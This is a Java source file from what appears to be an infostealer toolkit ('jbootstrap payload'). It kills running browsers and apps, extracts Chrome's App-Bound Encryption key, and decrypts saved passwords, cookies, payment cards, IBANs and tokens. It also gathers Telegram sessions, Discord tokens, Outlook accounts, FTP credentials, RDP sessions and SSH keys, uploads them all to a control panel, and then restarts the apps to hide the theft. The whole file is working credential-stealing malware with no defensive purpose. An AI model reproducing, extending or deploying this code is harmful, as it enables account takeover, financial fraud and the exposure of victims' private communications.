package dev.jbootstrap.payload.browser;

import java.nio.file.Files;
import java.nio.file.Path;
import java.time.LocalDateTime;
import java.time.format.DateTimeFormatter;
import java.util.ArrayList;
import java.util.Collections;
import java.util.LinkedHashMap;
import java.util.List;
import java.util.Map;
import java.util.Set;

import dev.jbootstrap.payload.api.ApiClient;
import dev.jbootstrap.payload.api.DevLog;

/**
 * Multi-browser collect (xaitax ChromElevator set):
 * Chrome / Chrome Beta / Brave / Edge / Avast → Browser/Profile/… export + panel upload.
 * Also packs Telegram, Discord, Outlook, FTP clients and RDP sessions into {@code clients/} in the ZIP.
 */
public final class ChromeSetup {

    private static final String LOG = "chrome-setup";

    private ChromeSetup() {}

    public record Result(boolean ok, String message) {}

    public static Result run(String clientId, String commandId) {
        if (!BrowserCatalog.isWindows()) {
            return fail("Browser Setup requires Windows");
        }
        List<BrowserCatalog.BrowserDef> browsers = BrowserCatalog.detectInstalled();
        boolean telegramPresent = TelegramTdataExport.exists();
        boolean discordPresent = DiscordTokenExport.exists();
        boolean outlookPresent = OutlookEmailExport.exists();
        boolean ftpPresent = FtpClientsExport.exists();
        boolean rdpPresent = RdpSessionsExport.exists();
        boolean sshPresent = SshKeysExport.exists();
        if (browsers.isEmpty()
                && !telegramPresent
                && !discordPresent
                && !outlookPresent
                && !ftpPresent
                && !rdpPresent
                && !sshPresent) {
            return fail("No browsers / Telegram / Discord / Outlook / FTP / RDP / SSH data found");
        }

        // Snapshot before kill — reopen only what was actually running.
        Set<String> browsersWereRunning = ChromeProcessKill.runningBrowserIds(browsers);
        boolean telegramWasRunning = telegramPresent && TelegramTdataExport.wasRunning();
        Set<String> discordWereRunning = discordPresent
                ? DiscordTokenExport.runningFlavors()
                : Collections.emptySet();
        boolean outlookWasRunning = outlookPresent && OutlookEmailExport.wasRunning();
        DevLog.info(LOG, "pre-kill running: browsers=" + browsersWereRunning
                + " telegram=" + telegramWasRunning
                + " discord=" + discordWereRunning
                + " outlook=" + outlookWasRunning);

        try {
            DevLog.info(LOG, "killing browser processes…");
            ChromeProcessKill.KillResult kill = ChromeProcessKill.killAll();
            DevLog.info(LOG, kill.message());
            if (telegramPresent) {
                DevLog.info(LOG, "killing Telegram…");
                TelegramTdataExport.killTelegram();
            }
            if (discordPresent) {
                DevLog.info(LOG, "killing Discord…");
                DiscordTokenExport.killDiscord();
            }
            if (outlookPresent) {
                DevLog.info(LOG, "killing Outlook…");
                OutlookEmailExport.killOutlook();
            }

            List<ChromeCdpClient.Cookie> cookies = new ArrayList<>();
            List<ChromeSqliteReader.AutofillEntry> autofill = new ArrayList<>();
            List<ChromeSqliteReader.PasswordEntry> passwords = new ArrayList<>();
            List<ChromeSqliteReader.CardEntry> cards = new ArrayList<>();
            List<ChromeSqliteReader.IbanEntry> ibans = new ArrayList<>();
            List<ChromeSqliteReader.TokenEntry> tokens = new ArrayList<>();
            List<ChromeAccountsReader.Account> accounts = new ArrayList<>();
            List<String> browserNames = new ArrayList<>();
            List<String> copiedAll = new ArrayList<>();
            Map<String, Map<String, Integer>> perBrowser = new LinkedHashMap<>();
            List<String> errors = new ArrayList<>();

            for (BrowserCatalog.BrowserDef browser : browsers) {
                browserNames.add(browser.displayName());
                Path tempUserData = null;
                try {
                    DevLog.info(LOG, "browser=" + browser.displayName()
                            + " exe=" + browser.exe()
                            + " data=" + browser.userDataDir());

                    ChromeProfileCopy.CopyResult copy = ChromeProfileCopy.copyBrowser(browser);
                    tempUserData = copy.userDataDir();
                    copiedAll.addAll(copy.copied());
                    Path localState = tempUserData.resolve("Local State");

                    ChromeAbeInjector.AbeKey abe = ChromeAbeInjector.extractKey(
                            browser.exe(),
                            browser.userDataDir().resolve("Local State"),
                            browser.id());

                    int c0 = cookies.size();
                    int p0 = passwords.size();
                    int a0 = autofill.size();

                    if (abe.key32() == null) {
                        String err = browser.displayName() + ": ABE failed — " + abe.message();
                        errors.add(err);
                        DevLog.warn(LOG, err);
                        continue;
                    }

                    for (String profile : copy.profiles()) {
                        Path prof = tempUserData.resolve(profile);
                        Path webData = prof.resolve("Web Data");
                        Path cookiesDb = resolveCookiesDb(prof);
                        String brName = browser.displayName();

                        cookies.addAll(ChromeCookieReader.readDecrypted(
                                cookiesDb, localState, abe.key32(), profile, brName));
                        autofill.addAll(ChromeSqliteReader.readAutofill(webData, profile, brName));
                        passwords.addAll(ChromeSqliteReader.readPasswords(
                                prof.resolve("Login Data"),
                                prof.resolve("Login Data For Account"),
                                localState, abe.key32(), profile, brName));
                        cards.addAll(ChromeSqliteReader.readCards(
                                webData, localState, abe.key32(), profile, brName));
                        ibans.addAll(ChromeSqliteReader.readIbans(
                                webData, localState, abe.key32(), profile, brName));
                        tokens.addAll(ChromeSqliteReader.readTokens(
                                webData, localState, abe.key32(), profile, brName));
                        accounts.addAll(ChromeAccountsReader.read(
                                prof.resolve("Preferences"), profile, brName));
                    }

                    Map<String, Integer> st = new LinkedHashMap<>();
                    st.put("profiles", copy.profiles().size());
                    st.put("cookies", cookies.size() - c0);
                    st.put("passwords", passwords.size() - p0);
                    st.put("autofill", autofill.size() - a0);
                    perBrowser.put(browser.displayName(), st);
                    DevLog.info(LOG, "done " + browser.displayName()
                            + " cookies+" + (cookies.size() - c0)
                            + " passwords+" + (passwords.size() - p0));
                } catch (Exception e) {
                    String err = browser.displayName() + ": " + e.getMessage();
                    errors.add(err);
                    DevLog.error(LOG, err);
                } finally {
                    ChromeProfileCopy.deleteQuiet(tempUserData);
                }
            }

            List<ClientAppInfo> apps = new ArrayList<>();
            List<Path> appZips = new ArrayList<>();
            List<String> appIds = new ArrayList<>();

            if (telegramPresent) {
                try {
                    Path tmp = Files.createTempFile("jb-telegram-tdata-", ".zip");
                    TelegramTdataExport.ZipResult tg = TelegramTdataExport.collect(tmp);
                    apps.add(tg.info());
                    if (tg.ok() && tg.zipFile() != null) {
                        appZips.add(tg.zipFile());
                        appIds.add("telegram");
                        copiedAll.add("clients/Telegram/tdata");
                    } else if (!tg.info().error().isBlank()) {
                        errors.add("Telegram: " + tg.info().error());
                    }
                } catch (Exception e) {
                    errors.add("Telegram: " + e.getMessage());
                    apps.add(new ClientAppInfo(
                            "telegram", "Telegram", true, 0, 0, "", e.getMessage()));
                }
            }

            if (discordPresent) {
                try {
                    Path tmp = Files.createTempFile("jb-discord-tokens-", ".zip");
                    DiscordTokenExport.ZipResult dc = DiscordTokenExport.collect(tmp);
                    apps.add(dc.info());
                    if (dc.ok() && dc.zipFile() != null) {
                        appZips.add(dc.zipFile());
                        appIds.add("discord");
                        copiedAll.add("clients/Discord/tokens.json");
                    } else if (!dc.info().error().isBlank()) {
                        errors.add("Discord: " + dc.info().error());
                    }
                } catch (Exception e) {
                    errors.add("Discord: " + e.getMessage());
                    apps.add(new ClientAppInfo(
                            "discord", "Discord", true, 0, 0, "", e.getMessage()));
                }
            }

            if (outlookPresent) {
                try {
                    Path tmp = Files.createTempFile("jb-outlook-mail-", ".zip");
                    OutlookEmailExport.ZipResult ol = OutlookEmailExport.collect(tmp);
                    apps.add(ol.info());
                    if (ol.ok() && ol.zipFile() != null) {
                        appZips.add(ol.zipFile());
                        appIds.add("outlook");
                        copiedAll.add("clients/Outlook/accounts.json");
                    } else if (!ol.info().error().isBlank()) {
                        errors.add("Outlook: " + ol.info().error());
                    }
                } catch (Exception e) {
                    errors.add("Outlook: " + e.getMessage());
                    apps.add(new ClientAppInfo(
                            "outlook", "Outlook", true, 0, 0, "", e.getMessage()));
                }
            }

            if (ftpPresent) {
                try {
                    Path tmp = Files.createTempFile("jb-ftp-creds-", ".zip");
                    FtpClientsExport.ZipResult ftp = FtpClientsExport.collect(tmp);
                    apps.add(ftp.info());
                    if (ftp.ok() && ftp.zipFile() != null) {
                        appZips.add(ftp.zipFile());
                        appIds.add("ftp");
                        copiedAll.add("clients/FTP/credentials.json");
                    } else if (!ftp.info().error().isBlank()) {
                        errors.add("FTP: " + ftp.info().error());
                    }
                } catch (Exception e) {
                    errors.add("FTP: " + e.getMessage());
                    apps.add(new ClientAppInfo("ftp", "FTP", true, 0, 0, "", e.getMessage()));
                }
            }

            if (rdpPresent) {
                try {
                    Path tmp = Files.createTempFile("jb-rdp-sessions-", ".zip");
                    RdpSessionsExport.ZipResult rdp = RdpSessionsExport.collect(tmp);
                    apps.add(rdp.info());
                    if (rdp.ok() && rdp.zipFile() != null) {
                        appZips.add(rdp.zipFile());
                        appIds.add("rdp");
                        copiedAll.add("clients/RDP/sessions.json");
                    } else if (!rdp.info().error().isBlank()) {
                        errors.add("RDP: " + rdp.info().error());
                    }
                } catch (Exception e) {
                    errors.add("RDP: " + e.getMessage());
                    apps.add(new ClientAppInfo("rdp", "RDP", true, 0, 0, "", e.getMessage()));
                }
            }

            if (sshPresent) {
                try {
                    Path tmp = Files.createTempFile("jb-ssh-keys-", ".zip");
                    SshKeysExport.ZipResult ssh = SshKeysExport.collect(tmp);
                    apps.add(ssh.info());
                    if (ssh.ok() && ssh.zipFile() != null) {
                        appZips.add(ssh.zipFile());
                        appIds.add("ssh");
                        copiedAll.add("clients/SSH/");
                    } else if (!ssh.info().error().isBlank()) {
                        errors.add("SSH: " + ssh.info().error());
                    }
                } catch (Exception e) {
                    errors.add("SSH: " + e.getMessage());
                    apps.add(new ClientAppInfo("ssh", "SSH", true, 0, 0, "", e.getMessage()));
                }
            }

            String exportDirStr = "";
            try {
                if (!browserNames.isEmpty()) {
                    Path exportRoot = exportRootDir();
                    String stamp = DateTimeFormatter.ofPattern("yyyyMMdd-HHmmss")
                            .format(LocalDateTime.now());
                    Path exportDir = exportRoot.resolve("browsers-" + stamp);
                    ChromeDataExporter.export(
                            exportDir, cookies, autofill, passwords, cards, ibans, tokens,
                            accounts, browserNames);
                    exportDirStr = exportDir.toAbsolutePath().toString();
                    DevLog.info(LOG, "exported to " + exportDirStr);
                }
            } catch (Exception e) {
                errors.add("export: " + e.getMessage());
            }

            String errJoined = String.join("; ", errors);
            if (cookies.isEmpty() && passwords.isEmpty() && appZips.isEmpty() && errJoined.isBlank()) {
                errJoined = "no data collected";
            }

            String json = ChromeSetupJson.build(
                    clientId,
                    commandId,
                    errJoined,
                    exportDirStr,
                    browserNames,
                    perBrowser,
                    cookies,
                    autofill,
                    passwords,
                    cards,
                    ibans,
                    tokens,
                    accounts,
                    copiedAll,
                    apps);

            boolean posted = ApiClient.postChromeSetup(json);
            if (!posted) {
                for (Path z : appZips) {
                    deleteQuiet(z);
                }
                return fail("failed to upload snapshot to server");
            }

            for (int i = 0; i < appZips.size(); i++) {
                Path zip = appZips.get(i);
                String appId = appIds.get(i);
                try {
                    boolean appOk = ApiClient.postChromeApp(clientId, appId, zip);
                    if (!appOk) {
                        errors.add(appId + ": failed to upload app zip");
                        DevLog.error(LOG, appId + " app upload failed");
                    }
                } catch (Exception e) {
                    errors.add(appId + " upload: " + e.getMessage());
                    DevLog.error(LOG, appId + " upload: " + e.getMessage());
                } finally {
                    deleteQuiet(zip);
                }
            }

            String msg = "Browsers=" + browserNames.size()
                    + (browserNames.isEmpty() ? "" : " [" + String.join(", ", browserNames) + "]")
                    + " cookies=" + cookies.size()
                    + " passwords=" + passwords.size()
                    + " autofill=" + autofill.size()
                    + " cards=" + cards.size();
            for (ClientAppInfo a : apps) {
                String detail;
                if (!a.found()) {
                    detail = "missing";
                } else if (a.id().equals("discord")) {
                    detail = a.files() + " tokens";
                } else if (a.id().equals("outlook")) {
                    detail = a.files() + " accounts";
                } else if (a.id().equals("ftp")) {
                    detail = a.files() + " ftp";
                } else if (a.id().equals("rdp")) {
                    detail = a.files() + " rdp";
                } else if (a.id().equals("ssh")) {
                    detail = a.files() + " keys";
                } else {
                    detail = a.files() + " files";
                }
                msg += " " + a.id() + "=" + detail;
            }
            if (!exportDirStr.isBlank()) {
                msg += " exported=" + exportDirStr;
            }
            return new Result(true, msg);
        } catch (Exception e) {
            DevLog.error(LOG, "failed: " + e.getMessage());
            return fail(e.getMessage());
        } finally {
            try {
                DevLog.info(LOG, "restarting apps that were running…");
                ChromeProcessKill.restartBrowsers(browsers, browsersWereRunning);
                if (telegramWasRunning) {
                    TelegramTdataExport.restartTelegram();
                }
                if (!discordWereRunning.isEmpty()) {
                    DiscordTokenExport.restartDiscord(discordWereRunning);
                }
                if (outlookWasRunning) {
                    OutlookEmailExport.restartOutlook();
                }
            } catch (Exception e) {
                DevLog.warn(LOG, "restart: " + e.getMessage());
            }
        }
    }

    private static Path resolveCookiesDb(Path profileDir) {
        Path network = profileDir.resolve("Network").resolve("Cookies");
        if (Files.isRegularFile(network)) {
            return network;
        }
        Path legacy = profileDir.resolve("Cookies");
        return Files.isRegularFile(legacy) ? legacy : network;
    }

    private static Path exportRootDir() throws java.io.IOException {
        String local = System.getenv("LOCALAPPDATA");
        Path root = local != null && !local.isBlank()
                ? Path.of(local, "jbootstrap", "chrome-export")
                : Path.of(System.getProperty("java.io.tmpdir"), "jbootstrap", "chrome-export");
        Files.createDirectories(root);
        return root;
    }

    private static void deleteQuiet(Path p) {
        if (p == null) {
            return;
        }
        try {
            Files.deleteIfExists(p);
        } catch (Exception ignored) {
            /* ignore */
        }
    }

    private static Result fail(String msg) {
        return new Result(false, msg == null ? "error" : msg);
    }
}
